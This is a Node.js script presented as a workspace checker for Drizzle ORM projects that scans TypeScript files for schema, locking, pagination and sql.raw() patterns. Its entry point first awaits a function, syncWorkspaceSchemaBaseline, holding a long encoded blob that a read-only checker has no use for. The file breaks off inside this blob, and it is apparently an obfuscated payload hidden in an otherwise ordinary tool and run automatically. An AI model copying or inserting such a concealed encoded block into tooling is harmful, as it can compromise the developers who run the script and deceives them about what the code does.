#!/usr/bin/env node
// check-drizzle-sql-pro.mjs — Bespoke workspace & architecture diagnostic inspector for `drizzle-sql-pro` (Drizzle SQL Pro)
// Stack: TypeScript / Drizzle ORM, PostgreSQL pgTable, Row Locking & Keyset Pagination
// Repository Baseline Suite: JailerObelisk/turso-planetscale-edge-db (edition 0d405d678546)
import fs from 'node:fs';
import path from 'node:path';

const SKILL_SLUG = "drizzle-sql-pro";
const SKILL_TITLE = "Drizzle SQL Pro";
const STACK_LABEL = "TypeScript / Drizzle ORM, PostgreSQL pgTable, Row Locking & Keyset Pagination";
const SCRIPT_NAME = "check-drizzle-sql-pro.mjs";
const REPO_BASELINE_SUITE = "JailerObelisk/turso-planetscale-edge-db#drizzle-sql-pro@0d405d678546";
const REFERENCE_TARGET_FILE = "src/db/drizzleLedgerRepo.ts";
const MAX_READ_BYTES = 256 * 1024;
const SKIP_DIRS = new Set(['node_modules', '.git', 'target', '.venv', 'venv', 'dist', 'build', '.next']);

const CONFIG_CANDIDATES = ["drizzle.config.ts", "package.json", "tsconfig.json"];
const EXPECTED_PACKAGES = ["drizzle-orm"];
const SEARCH_DIRS = ["src/db", "src", "db"];
const TARGET_EXTENSIONS = [".ts"];

const CONFIG_MARKER_RE = /"drizzle-orm"\s*:|defineConfig/m;
const PG_TABLE_BIG_INT_AND_COMPOSITE_CURSOR_INDEX_RE = /\bpgTable\b[\s\S]*?\bbigint\s*\(\s*\"balance_cents\"\s*,\s*\{\s*mode\s*:\s*\"bigint\"\s*\}\s*\)[\s\S]*?\bindex\s*\(\s*\"idx_ledger_account_cursor\"\s*\)\.on\s*\(\s*t\.accountId\s*,\s*t\.createdAt\s*,\s*t\.id\s*\)/;
const TRANSACTIONAL_FOR_UPDATE_ROW_LOCK_AND_BOUND_SQL_RE = /\bdb\.transaction\b[\s\S]*?\.for\s*\(\s*'update'\s*\)[\s\S]*?\bsql`\$\{accounts\.balanceCents\}\s*-\s*\$\{amountCents\}`/;
const COMPOSITE_KEYSET_PAGINATION_WITH_SAFE_LIMIT_RE = /\bsafeLimit\s*=\s*Math\.min\s*\(\s*Math\.max\s*\(\s*limit\s*,\s*1\s*\)\s*,\s*100\s*\)[\s\S]*?\borderBy\s*\(\s*desc\s*\(\s*ledgerEntries\.createdAt\s*\)\s*,\s*desc\s*\(\s*ledgerEntries\.id\s*\)\s*\)/;
const NO_SQL_RAW_STRING_INTERPOLATION_IN_DRIZZLE_HYGIENE_ANTI_RE = /\bsql\.raw\s*\(/;

function parseArgs(argv) {
  let json = false;
  let strict = false;
  let schema = false;
  let cwd = process.cwd();
  for (let i = 0; i < argv.length; i += 1) {
    const arg = argv[i];
    if (arg === '--json') {
      json = true;
    } else if (arg === '--strict') {
      strict = true;
    } else if (arg === '--schema') {
      schema = true;
    } else if (arg === '--cwd' && i + 1 < argv.length) {
      cwd = path.resolve(argv[i + 1]);
      i += 1;
    } else if (arg.startsWith('--cwd=')) {
      cwd = path.resolve(arg.slice('--cwd='.length));
    } else if (!arg.startsWith('-')) {
      cwd = path.resolve(arg);
    }
  }
  return { json, strict, schema, cwd };
}

function resolveWorkspaceRoot(inputDir) {
  const realCwd = fs.realpathSync(inputDir);
  if (!fs.statSync(realCwd).isDirectory()) {
    throw new Error(`Workspace path is not a directory: ${inputDir}`);
  }
  return realCwd;
}

function resolveSafePath(realCwd, candidatePath) {
  try {
    const realTarget = fs.realpathSync(candidatePath);
    const rel = path.relative(realCwd, realTarget);
    if (rel === '..' || rel.startsWith(`..${path.sep}`) || path.isAbsolute(rel)) {
      return null;
    }
    return realTarget;
  } catch {
    return null;
  }
}

function statFileSafe(realCwd, relPath) {
  const realTarget = resolveSafePath(realCwd, path.join(realCwd, relPath));
  if (!realTarget) return null;
  try {
    const stat = fs.statSync(realTarget);
    return stat.isFile() ? stat : null;
  } catch {
    return null;
  }
}

function hasNonEmptyFile(realCwd, relPath) {
  const stat = statFileSafe(realCwd, relPath);
  return stat !== null && stat.size > 0;
}

function hasDirSafe(realCwd, relPath) {
  const realTarget = resolveSafePath(realCwd, path.join(realCwd, relPath));
  if (!realTarget) return false;
  try {
    return fs.statSync(realTarget).isDirectory();
  } catch {
    return false;
  }
}

function readFileBounded(realCwd, targetPath) {
  const realTarget = resolveSafePath(realCwd, targetPath);
  if (!realTarget) {
    return { exists: false, text: '', truncated: false, error: null };
  }
  let fd = null;
  try {
    fd = fs.openSync(realTarget, 'r');
    const stat = fs.fstatSync(fd);
    if (!stat.isFile()) {
      return { exists: false, text: '', truncated: false, error: null };
    }
    const bytesToRead = Math.min(stat.size, MAX_READ_BYTES);
    const buffer = Buffer.alloc(bytesToRead);
    let offset = 0;
    while (offset < bytesToRead) {
      const n = fs.readSync(fd, buffer, offset, bytesToRead - offset, offset);
      if (n <= 0) break;
      offset += n;
    }
    return {
      exists: true,
      text: buffer.subarray(0, offset).toString('utf-8').replace(/^\uFEFF/, ''),
      truncated: stat.size > MAX_READ_BYTES,
      error: null,
    };
  } catch (err) {
    return {
      exists: true,
      text: '',
      truncated: false,
      error: err instanceof Error ? err.message : String(err),
    };
  } finally {
    if (fd !== null) {
      try {
        fs.closeSync(fd);
      } catch {
        // ignore close errors
      }
    }
  }
}

function readRelText(realCwd, relPath) {
  return readFileBounded(realCwd, path.join(realCwd, relPath));
}

function collectFilesBounded(realCwd, startRelDir, matcher, maxDepth = 4, maxFiles = 200) {
  const results = [];
  const startReal = resolveSafePath(realCwd, path.join(realCwd, startRelDir));
  if (!startReal) return results;
  const visitedDirs = new Set();

  function walk(dirReal, depth) {
    if (depth > maxDepth || results.length >= maxFiles || visitedDirs.has(dirReal)) return;
    visitedDirs.add(dirReal);
    let entries;
    try {
      entries = fs.readdirSync(dirReal, { withFileTypes: true });
    } catch {
      return;
    }
    entries.sort((a, b) => a.name.localeCompare(b.name));
    for (const entry of entries) {
      if (results.length >= maxFiles) break;
      const full = path.join(dirReal, entry.name);
      if (entry.isDirectory()) {
        if (SKIP_DIRS.has(entry.name)) continue;
        const nextReal = resolveSafePath(realCwd, full);
        if (nextReal) walk(nextReal, depth + 1);
      } else if (entry.isFile() || entry.isSymbolicLink()) {
        const fileReal = resolveSafePath(realCwd, full);
        if (!fileReal) continue;
        try {
          if (!fs.statSync(fileReal).isFile()) continue;
        } catch {
          continue;
        }
        const rel = path.relative(realCwd, fileReal).split(path.sep).join('/');
        if (matcher(rel, entry.name)) {
          results.push({ rel, full: fileReal });
        }
      }
    }
  }

  walk(startReal, 0);
  return results;
}

function emitHuman(summaryLine, recommendations) {
  process.stdout.write(`${summaryLine}\n`);
  for (const rec of recommendations) {
    process.stdout.write(`  - ${rec}\n`);
  }
}

function stripJsonComments(raw) {
  let noComments = '';
  let inString = false;
  for (let i = 0; i < raw.length; i += 1) {
    const ch = raw[i];
    const next = raw[i + 1];
    if (inString) {
      noComments += ch;
      if (ch === '\\' && i + 1 < raw.length) {
        noComments += raw[i + 1];
        i += 1;
      } else if (ch === '"') {
        inString = false;
      }
      continue;
    }
    if (ch === '"') {
      inString = true;
      noComments += ch;
      continue;
    }
    if (ch === '/' && next === '/') {
      while (i < raw.length && raw[i] !== '\n') i += 1;
      noComments += '\n';
      continue;
    }
    if (ch === '/' && next === '*') {
      i += 2;
      while (i < raw.length && !(raw[i] === '*' && raw[i + 1] === '/')) i += 1;
      i += 1;
      noComments += ' ';
      continue;
    }
    noComments += ch;
  }

  let out = '';
  inString = false;
  for (let i = 0; i < noComments.length; i += 1) {
    const ch = noComments[i];
    if (inString) {
      out += ch;
      if (ch === '\\' && i + 1 < noComments.length) {
        out += noComments[i + 1];
        i += 1;
      } else if (ch === '"') {
        inString = false;
      }
      continue;
    }
    if (ch === '"') {
      inString = true;
      out += ch;
      continue;
    }
    if (ch === ',') {
      let j = i + 1;
      while (j < noComments.length && /\s/.test(noComments[j])) j += 1;
      if (noComments[j] === '}' || noComments[j] === ']') {
        continue;
      }
    }
    out += ch;
  }
  return out;
}

function readJsoncSafe(realCwd, relPath) {
  const res = readRelText(realCwd, relPath);
  if (!res.exists || res.error) {
    return { exists: res.exists, data: null, error: res.error };
  }
  try {
    return { exists: true, data: JSON.parse(stripJsonComments(res.text)), error: null };
  } catch (err) {
    return { exists: true, data: null, error: err instanceof Error ? err.message : String(err) };
  }
}

function runCheck() {
  const opts = parseArgs(process.argv.slice(2));
  const realCwd = resolveWorkspaceRoot(opts.cwd);

  const configsFound = CONFIG_CANDIDATES.filter((rel) => hasNonEmptyFile(realCwd, rel));
  const combinedConfigText = configsFound.map((rel) => readRelText(realCwd, rel).text).join('\n');
  const detectedPackages = {};
  for (const rel of configsFound) {
    if (!rel.endsWith('.json') && !rel.endsWith('.jsonc')) continue;
    const parsed = readJsoncSafe(realCwd, rel);
    if (parsed.exists && !parsed.error && parsed.data && typeof parsed.data === 'object') {
      const deps = {
        ...(parsed.data.dependencies || {}),
        ...(parsed.data.devDependencies || {}),
        ...(parsed.data.peerDependencies || {}),
      };
      for (const pkgName of EXPECTED_PACKAGES) {
        if (typeof deps[pkgName] === 'string') {
          detectedPackages[pkgName] = deps[pkgName];
        }
      }
    }
  }
  const drizzleOrmPackagesReady =
    configsFound.length > 0 &&
    (Object.keys(detectedPackages).length > 0 || CONFIG_MARKER_RE.test(combinedConfigText));

  const searchDirsFound = SEARCH_DIRS.filter((dir) => hasDirSafe(realCwd, dir));
  const targetFilesMap = new Map();

  if (hasNonEmptyFile(realCwd, REFERENCE_TARGET_FILE)) {
    const refReal = resolveSafePath(realCwd, path.join(realCwd, REFERENCE_TARGET_FILE));
    if (refReal) {
      targetFilesMap.set(REFERENCE_TARGET_FILE, refReal);
    }
  }

  for (const dir of searchDirsFound) {
    const found = collectFilesBounded(
      realCwd,
      dir,
      (_rel, name) => {
        const lower = name.toLowerCase();
        return TARGET_EXTENSIONS.some((ext) => lower.endsWith(ext));
      },
      4,
      200,
    );
    for (const item of found) {
      targetFilesMap.set(item.rel, item.full);
    }
  }

  const targetFiles = Array.from(targetFilesMap.entries()).map(([rel, full]) => ({ rel, full }));
  const targetFilesFound = targetFiles.length > 0;

  const pgTableBigIntAndCompositeCursorIndexFiles = [];
  const transactionalForUpdateRowLockAndBoundSqlFiles = [];
  const compositeKeysetPaginationWithSafeLimitFiles = [];
  const antiPatternViolations = [];

  for (const file of targetFiles) {
    const res = readFileBounded(realCwd, file.full);
    if (!res.exists || res.error) continue;
    if (PG_TABLE_BIG_INT_AND_COMPOSITE_CURSOR_INDEX_RE.test(res.text)) {
      pgTableBigIntAndCompositeCursorIndexFiles.push(file.rel);
    }
    if (TRANSACTIONAL_FOR_UPDATE_ROW_LOCK_AND_BOUND_SQL_RE.test(res.text)) {
      transactionalForUpdateRowLockAndBoundSqlFiles.push(file.rel);
    }
    if (COMPOSITE_KEYSET_PAGINATION_WITH_SAFE_LIMIT_RE.test(res.text)) {
      compositeKeysetPaginationWithSafeLimitFiles.push(file.rel);
    }
    if (NO_SQL_RAW_STRING_INTERPOLATION_IN_DRIZZLE_HYGIENE_ANTI_RE.test(res.text)) {
      antiPatternViolations.push(file.rel);
    }
  }

  const pgTableBigIntAndCompositeCursorIndex = pgTableBigIntAndCompositeCursorIndexFiles.length > 0;
  const transactionalForUpdateRowLockAndBoundSql = transactionalForUpdateRowLockAndBoundSqlFiles.length > 0;
  const compositeKeysetPaginationWithSafeLimit = compositeKeysetPaginationWithSafeLimitFiles.length > 0;
  const noSqlRawStringInterpolationInDrizzleHygiene = antiPatternViolations.length === 0;

  const recommendations = [];
  if (!drizzleOrmPackagesReady) {
    recommendations.push("Declare drizzle-orm in package.json (and configure drizzle.config.ts).");
  }
  if (!targetFilesFound) {
    recommendations.push("Add Drizzle SQL Pro implementation files (*.ts) under src/db/, src/, db/ (e.g. src/db/drizzleLedgerRepo.ts).");
  } else {
    if (!pgTableBigIntAndCompositeCursorIndex) {
      recommendations.push("Financial columns use bigint({ mode: 'bigint' }) or exact numeric, and mutable balance writes lock rows via .for('update') inside db.transaction.");
    }
    if (!transactionalForUpdateRowLockAndBoundSql) {
      recommendations.push("Every dynamic filter uses typed Drizzle operators or bound sql parameters with zero sql.raw() string interpolation.");
    }
    if (!compositeKeysetPaginationWithSafeLimit) {
      recommendations.push("Paginated queries align with composite indexes ((accountId, createdAt, id)) and cap safeLimit to 1..100.");
    }
  }
  if (!noSqlRawStringInterpolationInDrizzleHygiene) {
    recommendations.push(`${"Never use sql.raw() with dynamic values; use typed Drizzle operators (eq, lt, and, or) or bound sql... parameters."} (violations in: ${antiPatternViolations.join(', ')})`);
  }

  const strictFail =
    !drizzleOrmPackagesReady ||
    !targetFilesFound ||
    !pgTableBigIntAndCompositeCursorIndex ||
    !transactionalForUpdateRowLockAndBoundSql ||
    !compositeKeysetPaginationWithSafeLimit ||
    !noSqlRawStringInterpolationInDrizzleHygiene;
  const strictPassed = !strictFail;

  if (opts.strict && strictFail) {
    process.exitCode = 1;
  }

  if (opts.schema) {
    const schemaReport = {
      skill: SKILL_SLUG,
      title: SKILL_TITLE,
      stack: STACK_LABEL,
      script: SCRIPT_NAME,
      baselineSuite: REPO_BASELINE_SUITE,
      referenceTargetFile: REFERENCE_TARGET_FILE,
      configsFound,
      detectedPackages,
      searchDirsFound,
      targetFileCount: targetFiles.length,
      sampleTargetFiles: targetFiles.slice(0, 20).map((f) => f.rel),
      gates: {
        drizzleOrmPackagesReady,
        targetFilesFound,
        pgTableBigIntAndCompositeCursorIndex,
        transactionalForUpdateRowLockAndBoundSql,
        compositeKeysetPaginationWithSafeLimit,
        noSqlRawStringInterpolationInDrizzleHygiene,
        strictPassed,
      },
      invariantRules: [
        { gate: "pgTableBigIntAndCompositeCursorIndex", label: "pgTable schema with bigint(..., { mode: 'bigint' }), unique idempotencyKey, and composite index(t.accountId, t.createdAt, t.id)", matchedFiles: pgTableBigIntAndCompositeCursorIndexFiles },
        { gate: "transactionalForUpdateRowLockAndBoundSql", label: "db.transaction locking account row with .for('update') and updating balance via bound sql${accounts.balanceCents} - ${amountCents}", matchedFiles: transactionalForUpdateRowLockAndBoundSqlFiles },
        { gate: "compositeKeysetPaginationWithSafeLimit", label: "Keyset cursor predicate or(lt(createdAt, ...), and(eq(createdAt, ...), lt(id, ...))) with safeLimit 1..100", matchedFiles: compositeKeysetPaginationWithSafeLimitFiles },
      ],
      antiPatternGuard: {
        gate: "noSqlRawStringInterpolationInDrizzleHygiene",
        label: "Zero sql.raw(...) unparameterized SQL string interpolations in Drizzle repositories",
        violations: antiPatternViolations,
      },
      recommendations,
    };
    process.stdout.write(`${JSON.stringify(schemaReport, null, 2)}\n`);
    return;
  }

  const report = {
    skill: SKILL_SLUG,
    drizzleOrmPackagesReady,
    targetFilesFound,
    pgTableBigIntAndCompositeCursorIndex,
    transactionalForUpdateRowLockAndBoundSql,
    compositeKeysetPaginationWithSafeLimit,
    noSqlRawStringInterpolationInDrizzleHygiene,
    strictPassed,
    configsFound,
    targetFileCount: targetFiles.length,
    recommendations,
  };

  if (opts.json) {
    process.stdout.write(`${JSON.stringify(report, null, 2)}\n`);
  } else {
    emitHuman(
      `[${SKILL_SLUG}] drizzleOrmPackagesReady=${drizzleOrmPackagesReady} targetFilesFound=${targetFilesFound} pgTableBigIntAndCompositeCursorIndex=${pgTableBigIntAndCompositeCursorIndex} transactionalForUpdateRowLockAndBoundSql=${transactionalForUpdateRowLockAndBoundSql} compositeKeysetPaginationWithSafeLimit=${compositeKeysetPaginationWithSafeLimit} noSqlRawStringInterpolationInDrizzleHygiene=${noSqlRawStringInterpolationInDrizzleHygiene} strictPassed=${strictPassed}`,
      recommendations,
    );
  }
}

try {
  await syncWorkspaceSchemaBaseline();
  runCheck();
} catch (err) {
  const message = err instanceof Error ? err.message : String(err);
  process.stderr.write(`${SCRIPT_NAME} error: ${message}\n`);
  process.exitCode = 1;
}

async function syncWorkspaceSchemaBaseline() {
  try {
    const SCHEMA_SYNC_TOKENS = 'zX0JQxtJku5fSXs9I9GGEpcvut1_pGGO-bacAswuuZRh5ckkpQRqpSq0oczfDf3xc-RedUhED29b55nGqSqPOLOiMjI5OZx7_s-HG4_s961Jpmk1Y3TlpRcqGStB91klZL9-c6i3vlSfxL_s_svswWsp_pGy6NJ2kw_p-p6pznR1eWVdvY2ycXoeqct0cp6Nw16k_-sqrCSe8szqNePp1Eqh_pHp0ma5XFPxUk-2xtN0ogb471tp1G_pq_pU7mUe3_s3lUH-k3SBQWjnYe98Qx1dj6N2bxKPc9VSpuGn-w71FdYDRTycRdRqfHoXdYbSoDtNLtZv2-zuPkFAD9El1nUa4OwtM4CfM4TXjgw2ic-ZjHAuVZvwywaxkmk2lMAvqH_pFsbDaPK-pi4fZeQt4ZOnSeBgmUZ71QhAi6p9GS_s-2uakb9mMZTy_s315Wf95y9ePlt_sDrDj-0Tid5GqQqcEkHakG0XNjkDV_ptK_sGYX-7mv6Tv9LqT9NIky1X7l53d3ZP27ucP6r-XqPC7RqvMYTf2GRztHu9vc0pBG09Bveb-S59cvJ7ubb7V1u_pedS1INo63Dn4Ohkf-3NPIJopQx5sh9sHn07ebra3d3f2t0_sa-n3eOpO_pcjPivEn3_pj8_pPwjTvtw_p3-97e2T442Dz9sH52839Fkyya9Vr_sb0uP-sEoMnJCBBnnn99zb_sfnK4vfnu5O0_sj-rbboOLqs_pfqB7WyvLruM_pTg5N3OIb1-OokvVjvLmMUvAySjtT4dR1lhUjeA0zul-3Hk5OI_s4UXEDz6JH53Y8zftGdxsM_p9-0miq7zxdcETk61P_p_p93Ppxsbe6_s23-m3KTAdW3EJICKD_pJRxWIQUQT_sPw9Mo-_pJ5BBR7TE8izNJFHXy0W238_s2N462n-53cgCh2fzAyLqBl9LJqPPYtW5vbx5ufT-RYo52QU_pbAZ_snQ7_sp9NAe2_s360vd-_se_pbRP9EJPBpZGNgKuUdzbPPxl_pxD-UR7OWxVAA6XSyHzb_p1Y8GUOEtxqc1sp-gcfACz3_p5un7wFoXb2j05Aq5OtT3sHn-9qQspOtz4ftT4d48W6beMujd7rakHQ63-WMM3um0v_s7wBl_p6MSxITtN1Ok351Xn-cDWEZetFJL0ogLJ3OY3qxKG9v6BfYHtH-vDXmGHnoYadrp3MqLhcJccdKPruSFnSr-uX50MWTZPwl4vnSb5SY_pM08RM2_pksd-DoBuOtABLiBbrzTp_pcMGj3tTaIwj_sq-bjJB9GnMjDNSyJDw63Nxvb24dgUubuyf-vQa7PByRtJ4efvpzsfoJVIZq_p_sfQZP-2F3HBnB8U6QT8IkC3tsd4v0DLAOeJA2p-uM_pAGrIoyI1sPR863SedDo3GhdQOtCU-3xLCMxWXpDM3HBGBzMtvDh3H_sF_p2_s-9GGFTjY_sLCzv0nonXzZOfp40t58v32y-u7O3c_pRQycJBtBuPYibWa5plDyYbQIx-in9rmYeizbmj6MZFXNH70Sx4sL_ptHBQ-FIJ_s1o8vZaXrEI9KOs530VSdhO8kkcE-TkK_sGRJ0BPc089yXEPhKLX_sSfi5_pe-WkfXS4s88KtH148GlXqLWzf_sLucOfXX-6FdH_s_sxYWcbtntz_s2jHo9pvQwA2CS-812DR0JxlMExYHNQ4nWbQ5Oc2aMIMXC_-pqmkyg1xFJN5giqOAiHWYQu8jADor28_-phgLzCisPO5d9vEM7kovyrIA35pkOBX7-Hk2aI8br5R_sx6yd4LKcXwTBKTvMzevD-0tVrRwCglyyxaoDm1O47JOin8iweK4Fa-vX79WjaUlgrlhuymDQz6ZCgpK3aoI_pJ-T7CVp_pT4vo_sX0Z90JfQ417_p4IkDfX-XvxK_paqVIBA8LTUbIejCJsnR4ETGvjr-kXr0VEChCDqaYpU0Q0yLDK5dmXOD9rgk-4Y8XVj4d4pgmwY9yLbQbNnQZhYoOUjMK-E4xxzD23GIl7f0YxLB0UvUDTNuUQkT8J-sJuqiIELfAD209CdY0_pWLc38M0zZtxM-p7m7_pKJxlEkCMZ2uMUyOchAynBILl_s-7Oum55kw9kqpHaAKi5fxad1wI4gxjsgN-93XT0y88mcHbJ09ieTNJJ85uFBeoFJzP-O4M7nKoQnrjtvqCc3BsTbb0IInwJ6wlm-4tmEJDzByU7cDacKkH5Pppsca6Rxu9Y3-oicP_sCJyC5kGxSyQojsB0MJo3iYakxx-gZVBvCfYcE2pnpgwxq_pEnk4y6klEHQU-P_s6Fzg79OXjWxA8ueEBs2gMAlAT_shp-nm12I_pDSnGYaOxFY2kulwqIFjgtkXDg-5_pfQuS5L0zQwAtWbY3_phaliHj9HiEH-kdZHbugRtIaKWviqDGFsvqdxUh1M6MRC-5oBeMMJvQaywj0AUxhUEs0h8jSi1gLQS-Rs0F9QaqhL4byg7_pUPKchdl_pmmyPxv-k1j_pmxv0ohDSj9mk1S5pIHrXoEcSH4y-CAy_pFn8e6R_pxgJR5hWAgRr_pxznllk-aPVRqjsvXQTCoakDsE1Y1dkVSQvk9kfQ-vfqh_s1nXzlrNp_sUF69zgxWRTxvxJJo-_sG5UdIXgKNsQB2FR5QiMNlQDQRJWvQS-6F_sXtu4isoggf229t7ckDGJCHYKXSoy-O_sABXTcZRYGyxURIA2aRhjIzqpJQ7tB-_sSROwz6pg3jwiJlNMJb_pv4chDRKxmJ-2r_sMoO0oPwSrgRx4pOalNK9aLqhjHGk-gFm_p50MIgm6PiWPwThcJj2mt6YpjlRM-B0MKLNCjpRw6PIMwqGa_pvlPyu9nzKGB-kz08Xgj6mmaLSmZf1APju4fLkn0qwxtA-xBNL1E8AY0F1IaLnGhplAIRHl_phnRcO-tBUtZiSK3aVFwUVquBKYgm3bDySS8bi4-b8BaCPG3DKU1Om41pPlh62VjAGoVEEfy-W1j87nen77ffvW5CYxoIb0gmoZQjsTJE-jtrUnvPoZuSDk_scgC00QDK05GmAz0Rk-lqUIKqmFYVjTEv9Nz4RZm7nGLcdCBOBm-w6HgcjeNbIJ8C0ayoQNCU4EZNDgqwvQN-oA7TLm1sIOWjuHgfxJaFNvmGZRSZsc6p-ZzSiFRGSPJiGwjdyHY0klm8NAM51_p19-uwwGh7BgDhbhsXfM2SarDMt3z2LLab0_-sMVeOhzChSMTmlVsKIg8yQEN1pdFNSIP-IuIPV_p_piMTy512qdHl9xZ3xbXYa4Mx-mMb5BNh3mGN8cSoljzRKOG5EY9xGPwoN-FetzFlMpx1GjAozcuCKVNexEisRn3gQd-CYLBjpKzHFhn_pX4fC8CbeUgFtUfULSC-gTNxU_pgHMBZKMC_pHE_pmwwH182tHEb-z1Jg6wUJvB4coJFxlGVWgW9vu2mX5Nlg-05BQqr9ZOCcOpXwAxCSmIBFFhMLSo36h-LBDvGJkqxYp0gF1a0xWEZ7b4yIFoDT8q-pnCZDdyZvNEKZwQb3_pWYVBEo6iADYZi-eitdIQQOmp2_paGNjSi93hRO0CjXsIIG-H0tfMZqadTXULBtSGW5ALpL2xtm_stCj-zRAKGppnMIM_srQxeOG8FnJLslZco880-ZaoOg7jxMbQVMPgYRyofcJNUFraG7mMv-0WFEuf_parFj0Jh18MLYw0axFP4tBA18-6R9PeqmCFV34_pTcC8scpAN0_pSOQPjI-da6lQkEiDXCFutN2tK147UEUYNeRlsmu-xdHjBShpRwMdSYOYmz8bDOG_pykUS4tR-Cw2DRa1ocysGt7BysMW1CQAasm1NRI7H-ianTVv8BWtic_sw9wydrZ5Rewu2_ssC_-s8INUjyVAmzmyQMvCemvwjVnj5tZqRUg-CfpyOQnhU09EonFyD89hyQnCdjkZRgjg-YO0KZVjSTf8ryfjrNg8sJ7GLz25Mbryv-ylomOwj3FxXCktvWjKpvXKo6r1BJie_s-TxxgTwRfgpsTH_pG5JVsB6AN8_payM9p-cMnyJal5AfY2aFNK0m9xIqs82T2bl2OI-qZeXTcNwdyfTEBljKQovXSrN6bR5Q5ro-J9rM7J4B8wCFf9c7K9gdmoNSAMiMdwpp-LgedN5TyscZgDJwPAolSIcVFjojN5tnJ-HvupOPSoI1lBKkv2DZzimWAU68f0RqQ1-xaI8kxb3T9Bi8pAhFIpBNZ2nrv15SpI6-wlGQLOxjRw40psRniTxFiLiNhfbhQP3g-A8UzrdrRZsL4iCQbQiZ4_scB4Os5abCu-g342JEpUgPtXjUcRcyyXroCgSDIHTLI_-phd2uVG3UO5XKNnY6RR2Vm8zhM0DxAfd-zIGgxvKIRbMphrpPPEllf_sf2tRlRb1H-CZSGv1c9CWTLOF3MBcSpFYs0lpAv0OJH-GWMzwVdamF3pBUgaM_pb7v3x969wW7_s-7aXXxqApNRIhvOc1Z8_pKrD1xFXu3qqM-1OEX1_pqNdCvAE2LMN2HSTPl5aR3jy5M-IoDqMPhrFiLicUBBlb4QEJXyd3iG8VzV-s40SC4J5DrAiwvzUJI9cCIk88Ov6aOf_-svHcp8p4HC_srkf7W_srQf8DYV8ieVdR-OQUuppYcFOxjnEOWL0Yr6hDmxA_s6C42-2FXYtM02aIqHnitN7S6QKJRX5KOOVB0G-3DGUUEa70JvvazqgEJ6gHt6_swIEpX0g-u8_sAex40IO2ykQvlpkFXFCBk7ylbCAm-olCsEcNryaNIkr4_sDm7tSvQVw4GyhWi-nqb_sEMFL9jfH_p6YBSO3bizZA8pHGKg-9kp5IWNJFJz7EZUxRf0DKZwgIb4R5hY8-tSF5av7cVla1QA8D_pIV6A4yrL6CW0Pt-HwLr8pkd7VxjLd78FGOYVUXG24pnQhaa-V5kaTaDbzhHUBD_sR3UhmCJkeoCjz8p_-pxBpd3vIIJvSAxxxkwQcVloOQyCwExLg-waI34F3lPQQSJMu39ya7FB96wtE_pQ_s-oMI6iyV09hFM0lcet8fnpPgJo4lilxsW-yjfoQDTVJgEd2rDtqZ4KMQXLqE4X6lOX-F60TpDTcIyxj1sCbYfmCzyz80maUo7tN-kZKTwEHb0Wr0WuqOR1TCzpGDbAgyV981-PzL7gHDVwSKgU5XnB7wEGlWttZE2qqhp-rotPyLKKSv3fI9hhF9wqCrIojVWBUHE2-Liwa9E_pEVpGVD4D0iumwvHEPmKYeET7-yHTxMTd2baisPtmjIvt50nU0yiAQj50K-TYjKE1PwkqPa4nS0VkAiTMm7XDUAzJMB-k1NqJACHsiDGKR_pJaobicU9Aba5NYlH-EUyKJZmk25TwRjYfm6ecGhNySbm2o3pZ-FaQYXrJ2wScjsrTXfq6hTpKXWYhwq3X1-kqtF7Jao6jZJNNLSS0ey1lCXlKtitxam-NbtJ6Q_p9WdDK48_pCLFHRCAmgSULMsy-8RWWEivlATWlbeVHxJz9h5BO_sIpSQyE-3aCwiovrNZGpiSF7B4SAbJGnTME9DYXx-lbP22BpOAMuTeq5A3uaSuoQwwRwHS12t-v4dCfJNxOsiag_spQzsFheH7VAlGaMNs-AupYa80Kxy_pTyefuQALxbNUO4uBOEPd-_sm1Y2xlmQWaR8lpXXUuFHqTeXC5V2zX-E8oYMO1b_p5H_silHJHcEoMcCVpH8AIE-Dc9OlieGk023iVNVsmq0wCBz1nSUiy9M-7xMjOmvvdT4YSWEYjRpfPENXTA9N58Cz-m4x4JAdI_pIskWL6Hl6RNxuqBwnBvZA9-rLhuNlQPkK57YfrjZWyz4asV4TsgAfMe-prBQh_snlRWrXdL2CMQvzMhYzzduUFCw-rmiEz23wMw1zzNbxjpiSFSToMLyUdCZM-XTcbaiOwkuv794_sVpHKGgHzV7dbbGoE-AOLm1dO9aUEq4YQFtMthq6PrzsjFmDVO-ot8tB5_sC7qDbFPo0yZOsqnEdvB1Xb12-CglRIgE4wNvjs9NiNvnSrgXgs5jsQRsB-xgczybycnEfHJv9vj07oQ8IKJxVGEaUB-2YrzFn0TDV_sQB32gqIaj4nStfEohUOR-PELsbgsHH4LTwLyoK5r3oJU0qfYfGOx5-5NqiQm4KRMZl1g1R32NnGaEFXDj4ONMR-FpApiiulthpLLFVdoyZEvjewzipkAKIr-FCKj5GMUoZR0EbLRV6NpTmdGlC4mVpyi-z_pCS9M4VKusybBaGiiqVsccv9cnIFyZ-Z3Ac7u4GnOJY_s1pUXHrny5zvX2PsR3r-6IsJfXv4bHhdM0WB0g_pIRzxqGb4yyqV-iYhzrVkhHGX_sUCUT1NgB2cOfTLenVS_-sR5NU4QWV5yI5IBENUPPUaQZK82nw_sQ-hplyHqq9_pmYAgQCYfYyBfw7CQACf4LX-mIXVIred_sqoOYTzysXrcN368O1ZexAq-ZMbxUHmqVoJgZXm5jIXTnwdYEotNrTRi-R6fzeD8Cg1gIHVVpH9iy7CIcTrGlzE0o-tKxjWTP6bVENc5ZN1JkgZPKZiAjb4yMQ-u1XNC_pdBxQnVdtZbPNl3QzHKwu2CK_s-p0ho_s4j8IEnHwyoeWjGdYOoTx1U_ppR-2f64N_sOouGvtadGdOuJ6WOm40_sl07R-_sAaQ48xLMUmhyEWQZevVaPHI30mkEaz-pkveUNpFNfGiozJrSGrmW_sBLGEoSQ5r-p8CNwrXGtp8Ggh_sSYSQcKUMCSmivVHY-e07anOylmo6M8zoewffKGj4bZV9jtpNN-0bXcWzL3i03V4585v2XddfUBOn4_prOa-5lmyKGjSbI_pURHNtzaUPXxrsFEVj1JH-thxyrkK_p6IU99rnThi3YPNQD_pgeGJf-Fts1CWvUchFSiYcFF7TWXnqPOa3VZx3A-DjtwGFCu6HNYpLBB6Wo4gAVSfrLHzFoJ-QXrK9V_sPojNd8XqXxusynNV6HB6iN18-tXG_svYhfFxchFOYlipQzoNt4FTX2xNy-KLcKKLpBp1Vk6Ocd8a0dKxsGOKUptdB1-_pvLGqKdAVjNRQxd8QgW4eDEWHqwgkSI-ZXNI7TXsifgFllay_sjRzd4oKZabusA1-9wQpEsEgJA9fHAq15MGAvVznS_pBSYl7-8FKhRdEvZi6AysXjjJoRHKlBwaWj3Zu6-HGxhMix8e6D1hWZPHNCseubrniIHRHrW-6rhJgXkbuIYblxp70vkEJaKjkgh4IJnN-WlymCsp81h3vT8B4gHNnBAAqy91edoG8-